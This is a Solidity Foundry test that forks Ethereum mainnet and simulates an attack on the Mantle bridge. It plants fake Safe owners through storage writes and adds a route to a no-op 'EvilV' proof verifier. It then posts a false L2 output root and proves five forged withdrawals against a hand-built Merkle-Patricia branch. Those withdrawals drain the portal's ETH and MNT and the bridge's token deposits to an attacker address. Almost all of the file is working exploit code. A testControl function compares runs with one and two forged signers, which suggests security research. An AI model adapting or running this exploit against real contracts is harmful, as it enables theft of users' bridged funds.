// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
struct W { address addr; uint256 x; uint256 y; uint256 k; }
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function startPrank(address) external; function stopPrank() external; function deal(address, uint256) external; function warp(uint256) external; function roll(uint256) external; function store(address, bytes32, bytes32) external; function load(address, bytes32) external view returns (bytes32); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function createWallet(uint256) external returns (W memory); function addr(uint256) external returns (address); function mockCall(address, bytes calldata, bytes calldata) external; function clearMockedCalls() external; }
interface T { function balanceOf(address) external view returns (uint256); function transfer(address, uint256) external returns (bool); function approve(address, uint256) external returns (bool); function totalSupply() external view returns (uint256); function decimals() external view returns (uint8); }
abstract contract Base {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string k, uint256 v); event log_named_address(string k, address v); event log_named_bytes(string k, bytes v); event log(string s);
    address constant ME = address(0xC0FFEE77);
    function setUp() public virtual { vm.createSelectFork(vm.envString("RPC"), 26738500); }
    function sg(uint256 k, bytes32 h) internal returns (bytes memory) { (uint8 v, bytes32 r, bytes32 s) = vm.sign(k, h); return abi.encodePacked(r, s, v); }
    function es(bytes32 h) internal pure returns (bytes32) { return keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", h)); }
}

struct WT { uint256 nonce; address sender; address target; uint256 mnt; uint256 eth; uint256 gas; bytes data; }
struct RP { bytes32 v; bytes32 s; bytes32 m; bytes32 h; }
interface Ora { function proposeL2Output(bytes32, uint256, uint256, bytes calldata) external payable; function nextBlockNumber() external view returns (uint256); function nextOutputIndex() external view returns (uint256); function checkpointBlockHash(uint256) external; function verifier() external view returns (address); }
interface Por { function proveWithdrawalTransaction(WT calldata, uint256, RP calldata, bytes[] calldata) external; function finalizeWithdrawalTransaction(WT calldata) external; }
contract EvilV { function VERIFIER_HASH() external pure returns (bytes32) { return 0xdeadbeef00000000000000000000000000000000000000000000000000000000; } function verifyProof(bytes32, bytes calldata, bytes calldata) external pure {} }
interface SF { function nonce() external view returns (uint256); function getTransactionHash(address,uint256,bytes calldata,uint8,uint256,uint256,uint256,address,address,uint256) external view returns (bytes32); function execTransaction(address,uint256,bytes calldata,uint8,uint256,uint256,uint256,address,address,bytes calldata) external payable returns (bool); }
contract MantleRoute is Base {
    SF constant S = SF(0xCafEf00d348Adbd57c37d1B77e0619C6244C6878); address constant GW = 0x3B6041173B80E77f038f3F2C0f9744f04837185e;
    function addRoute(uint256 nk) internal returns (bool ok) {
        uint256 k1 = 0xA11CE; uint256 k2 = 0xB0B; if (vm.addr(k1) > vm.addr(k2)) (k1, k2) = (k2, k1);
        vm.store(address(S), keccak256(abi.encode(vm.addr(k1), uint256(2))), bytes32(uint256(1))); if (nk > 1) vm.store(address(S), keccak256(abi.encode(vm.addr(k2), uint256(2))), bytes32(uint256(1)));
        bytes memory d = abi.encodeWithSignature("addRoute(address)", address(new EvilV())); bytes32 h = S.getTransactionHash(GW, 0, d, 0, 0, 0, 0, address(0), address(0), S.nonce());
        bytes memory sig = abi.encodePacked(sg(k1, h), sg(k2, h)); bytes memory r;
        vm.prank(ME); (ok, r) = address(S).call(abi.encodeWithSelector(SF.execTransaction.selector, GW, 0, d, 0, 0, 0, 0, address(0), address(0), sig)); if (!ok) emit log_named_bytes("  Safe refused with", r);
    }
    Ora constant O = Ora(0x31d543e7BE1dA6eFDc2206Ef7822879045B9f481); Por constant P = Por(0xc54cb22944F2bE476E02dECfCD7e3E7d3e15A8Fb); address constant BR = 0x95fC37A27a2f68e3A647CDc081F0A89bb47c3012; address constant MS = 0x676A795fe6E43C17c668de16730c3F690FEB7120; address constant PR = 0xbc6ff929C644E4293F87df0Da8387670cDDc0834;
    address constant MNT = 0x3c3a81e81dc49A522A592e7622A7E711c06bf354;
    WT[] w; bytes32[5] keys; bytes[5] leaf; bytes branch; RP rp;
    address[4] l1 = [0xd5F7838F5C461fefF7FE49ea5ebaF7728bB0ADfa, 0x68749665FF8D2d112Fa859AA293F07A622782F38, 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48, 0xdAC17F958D2ee523a2206206994597C13D831ec7];
    address[4] l2 = [0xcDA86A272531e8640cD7F1a92c01839911B90bb0, 0x6199CCd9273A1E0e41e2cC18d9dAcd1E9382F58E, 0x09Bc4E0D864854c6aFB6eB9A9cdF58aC190D0dF9, 0x201EBa5CC46D216Ce6DC03F6a759e8E766e956aE];
    function kk(WT memory t) internal pure returns (bytes32) { bytes32 h = keccak256(abi.encode(t.nonce, t.sender, t.target, t.mnt, t.eth, t.gas, t.data)); return keccak256(abi.encode(keccak256(abi.encode(h, uint256(0))))); }
    function mk(uint256 i, uint256 n, uint256[4] memory a, uint256 eth, uint256 mnt) internal view returns (WT memory t) {
        n += 1 << 240; // version 1 nonce
        if (i == 0) return WT(n, address(0xbad), ME, mnt, eth, 100000, "");
        bytes memory b = abi.encodeWithSignature("finalizeBridgeERC20(address,address,address,address,uint256,bytes)", l1[i-1], l2[i-1], ME, ME, a[i-1], "");
        bytes memory m = abi.encodeWithSignature("relayMessage(uint256,address,address,uint256,uint256,uint256,bytes)", n, 0x4200000000000000000000000000000000000010, BR, uint256(0), uint256(0), uint256(400000), b);
        return WT(n, 0x4200000000000000000000000000000000000007, MS, 0, 0, 900000, m);
    }
    function build() internal {
        uint256[4] memory a; for (uint256 i; i < 4; i++) { (, bytes memory e) = BR.staticcall(abi.encodeWithSignature("deposits(address,address)", l1[i], l2[i])); a[i] = abi.decode(e, (uint256)); }
        uint256 used; uint256 n = 1 << 200; bytes32[16] memory ch;
        for (uint256 i; i < 5; i++) { WT memory t; bytes32 k; uint256 nib; while (true) { n++; t = mk(i, n, a, address(P).balance, T(MNT).balanceOf(address(P))); k = kk(t); nib = uint256(k) >> 252; if (used & (1 << nib) == 0) break; } used |= 1 << nib; w.push(t);
            leaf[i] = abi.encodePacked(hex"e2a0", bytes32((uint256(k) & ((1 << 252) - 1)) | (3 << 252)), hex"01"); ch[nib] = keccak256(leaf[i]); }
        bytes memory p; for (uint256 i; i < 16; i++) p = ch[i] == 0 ? abi.encodePacked(p, hex"80") : abi.encodePacked(p, hex"a0", ch[i]); p = abi.encodePacked(p, hex"80");
        branch = abi.encodePacked(hex"f8", uint8(p.length), p);
        rp = RP(0, keccak256("s"), keccak256(branch), keccak256("h"));
    }
    function run(bool forged) internal {
        build(); uint256 l1b = block.number - 1; O.checkpointBlockHash(l1b); uint256 idx = O.nextOutputIndex(); uint256 bn = O.nextBlockNumber(); vm.warp(block.timestamp + 6 hours); bytes32 root = keccak256(abi.encode(rp.v, rp.s, rp.m, rp.h));
        emit log_named_address("oracle verifier", O.verifier()); emit log_named_uint("route added by the Safe", addRoute(forged ? 2 : 1) ? 1 : 0);
        vm.prank(PR); (bool ok, bytes memory e) = address(O).call(abi.encodeWithSelector(Ora.proposeL2Output.selector, root, bn, l1b, hex"deadbeef00")); emit log_named_uint("false state stored", ok ? 1 : 0); if (!ok) { emit log_named_bytes("  refused with", e); return; }
        for (uint256 i; i < 5; i++) { bytes[] memory pf = new bytes[](2); pf[0] = branch; pf[1] = leaf[i]; vm.prank(ME); P.proveWithdrawalTransaction(w[i], idx, rp, pf); }
        uint256 t0 = block.timestamp; vm.warp(t0 + 11 hours); vm.prank(ME); (ok,) = address(P).call(abi.encodeWithSelector(Por.finalizeWithdrawalTransaction.selector, w[0])); emit log_named_uint("paid after 11 hours", ok ? 1 : 0);
        vm.warp(t0 + 12 hours + 1); uint256 b0 = ME.balance;
        for (uint256 i; i < 5; i++) { vm.prank(ME); P.finalizeWithdrawalTransaction(w[i]); }
        emit log_named_uint("ETH paid (wei)", ME.balance - b0); emit log_named_uint("ETH left", address(P).balance); emit log_named_uint("MNT paid", T(MNT).balanceOf(ME) / 1e18); emit log_named_uint("MNT left", T(MNT).balanceOf(address(P)));
        for (uint256 i; i < 4; i++) { emit log_named_uint("token paid", T(l1[i]).balanceOf(ME)); emit log_named_uint("token left", T(l1[i]).balanceOf(BR)); }
    }
    function testForged() public { run(true); } function testControl() public { run(false); }
}
